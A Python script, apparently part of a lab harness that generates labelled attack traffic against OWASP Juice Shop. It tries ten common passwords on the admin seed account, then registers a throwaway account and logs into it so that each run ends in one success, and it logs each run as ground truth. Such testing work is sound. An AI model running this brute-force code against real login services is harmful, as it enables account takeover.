"""Brute-force /rest/user/login with common passwords, ending in one real success."""

from __future__ import annotations

import sys
import uuid

import requests
from _safety import target_url
from groundtruth import log_attack, now

COMMON_PASSWORDS = [
    "123456",
    "password",
    "admin",
    "letmein",
    "qwerty",
    "password1",
    "admin123",
    "welcome",
    "iloveyou",
    "monkey",
]
TARGET_EMAIL = (
    "admin@juice-sh.op"  # well-known Juice Shop seed account, guessed as a target
)


def register_victim(base: str) -> tuple[str, str]:
    """Create one fresh account so the brute force has a password it will actually find."""
    email = f"bfvictim-{uuid.uuid4().hex[:6]}@lab.test"
    password = "Summer2024!"
    requests.post(
        base + "/api/Users",
        json={
            "email": email,
            "password": password,
            "passwordRepeat": password,
            "securityQuestion": {"id": 1},
            "securityAnswer": "blue",
        },
        timeout=15,
    )
    return email, password


def try_login(base: str, email: str, password: str) -> requests.Response:
    return requests.post(
        base + "/rest/user/login",
        json={"email": email, "password": password},
        timeout=15,
    )


def main() -> int:
    base = target_url()
    start = now()

    print(
        f"[bruteforce] guessing {len(COMMON_PASSWORDS)} passwords against {TARGET_EMAIL}"
    )
    for pw in COMMON_PASSWORDS:
        r = try_login(base, TARGET_EMAIL, pw)
        print(f"  {TARGET_EMAIL} / {pw} -> {r.status_code}")

    # Guarantee a real success at the end: create an account, then "guess" its password.
    email, password = register_victim(base)
    print(f"[bruteforce] final attempt against {email} (known-good password)")
    r = try_login(base, email, password)
    print(f"  {email} / {password} -> {r.status_code}")

    log_attack(
        "bruteforce_login",
        "bruteforce_login.py",
        start,
        notes=f"{len(COMMON_PASSWORDS)} guesses vs {TARGET_EMAIL}, then success vs {email}",
    )
    return 0 if r.ok else 1


if __name__ == "__main__":
    sys.exit(main())
